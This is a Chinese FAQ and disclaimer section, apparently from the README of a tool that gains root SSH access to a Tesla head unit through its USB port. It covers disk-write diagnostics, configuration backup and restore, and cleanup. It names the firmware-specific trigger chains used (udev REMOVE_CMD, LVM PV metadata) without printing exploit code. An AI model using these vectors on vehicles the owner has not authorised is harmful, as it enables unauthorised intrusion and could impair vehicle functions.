另外 GUI 在提权前会复核 `selectedDisk` 节点是否还在（拔出或重新枚举后 `/dev/disk4` 可能已变成另一台设备），不在就自动刷新列表并提示重选。诊断命令：`Contents/MacOS/RootSSH --write-probe /dev/diskN`（输出 euid / CDHash / 两条 open 路径 errno / `geom_source`=`ioctl|iokit|diskutil` / `geom_err` / `geom_total` / `geom_bps`）。

**Q：macOS 写盘报「读不到设备几何信息（/dev/disk4）（进程 euid=0）」？**
这不是权限问题（euid=0 说明提权成功），而是几何信息那一步没读到容量。现在依次试三条路并把 errno 带出来：① `open` 双节点（`/dev/rdiskN` 与 `/dev/diskN`）+ `DKIOCGETBLOCKSIZE/BLOCKCOUNT`；② **IOKit 直接读 IOMedia 的 `Size`/`BlockSize` 属性（不 open 设备节点，open 被拒时也能拿到容量）**；③ `diskutil info -plist`（`TotalSize`/`DeviceBlockSize`）。三路全挂才报错，并给出「节点在不在 / 是不是整盘 / 是不是分区或合成 APFS 容器 / 要不要刷新 U 盘」的排查文本。
另外 GUI 在提权前会复核所选盘节点是否还在（拔出或重新枚举后 `/dev/disk4` 可能已变成另一台设备），不在就自动刷新列表并提示重选。诊断命令：`Contents/MacOS/RootSSH --write-probe /dev/diskN`（输出 euid / CDHash / 两条 open 路径 errno / `geom_source`=`ioctl|iokit|diskutil` / `geom_err` / `geom_total` / `geom_bps`）。

**Q：②页的配置读出来是空的？**
隧道未连通时回落到内置 `catalog.tsv`（320 项，只有默认值没有当前值）。连通后走 `car_config.py --dump` 读车机真实值。

初读备份只保存目录中的配置项。软件从本次返回的数据中识别唯一的 17 位 VIN（`VIN`、`*_VIN`，以及实车 `ldvs` 的 `VAPI_apeSettingsVIN` / `VAPI_apeBackupSettingsVIN` 字段），按其摘要分别保存初读值。未能识别、读取失败或记录损坏时不自动还原。旧版 `initial_config.json` 原样保留，不会自动迁移。新版首次读取的值只代表当时的车况，可能已包含之前的改动。

首次读取时缺少的配置项会在之后读到非空值时单独备份，原始备份保持不变。“只看可改”和还原操作仅适用于目录默认值明确为 true 或 false，且当前值、初读值均通过布尔校验的开关。数值、枚举和列表仍可查看及导出。修改和还原前会重新核对车辆、当前值和初读值。批量还原只处理当前筛选结果中的已改项。没有匹配项或没有可还原的变化时，批量还原不可用。要还原全表，请先清空搜索和筛选，再核对确认框中的数量。遇到失败时停止，已完成的项目不会自动撤销。命令行修改和还原现在也必须提供对应预览中的车辆和配置快照标识。

文件内容没有变化时，保存不会覆盖旧备份。两端在保存前重读原文，发现其他修改时保留草稿并停止保存。核对和实际保存之间仍可能有其他程序改写文件。同名上传不会自动生成备份，确认前请核对目标路径。打开中的同名文件禁止直接覆盖。

macOS 文件编辑器在保存前，将打开时的原文暂存于用户的 `~/Library/Application Support/TeslaRootSSH/Recovery` 目录。确认成功后删除这份临时原文。失败或应用中断时会留下只读副本，可能包含私人数据。请先核对原文件和副本，确认恢复后再清理。

**Q：AI 页会不会把我的车机数据传出去？**
候选在本地按关键词匹配。测试连接时会向填写的服务地址发送请求和 API 凭据，请只使用信任的地址。

---

## 免责声明

本项目仅供**你自己拥有或获授权**车辆的安全研究与自用调试。

- 物理前提：能接触到车机 USB 口
- 适用前提：200.x 及以下固件支持 udev `REMOVE_CMD` 触发链（且 `libblkid` 会把 `E:xxx` 导出成环境变量）；2026.26.300.12 走 LVM PV 元数据触发链（`lvm_usb.py` / 2b 区按钮）；两条链都需实测
- 改动车机配置有风险，可能导致功能异常或 OTA 失败。**请先记下原始值，改完确认再离开**；程序在写入前会自动备份
- 研究结束请清理：车机上的 `/home/tesla/fixip.sh`、`revwatch.sh`、`.ssh/sshd_tesla.conf` 及开机自启；电脑上点「停止后台服务」或 `./run.sh stop`

因使用本项目产生的一切后果由使用者自行承担。
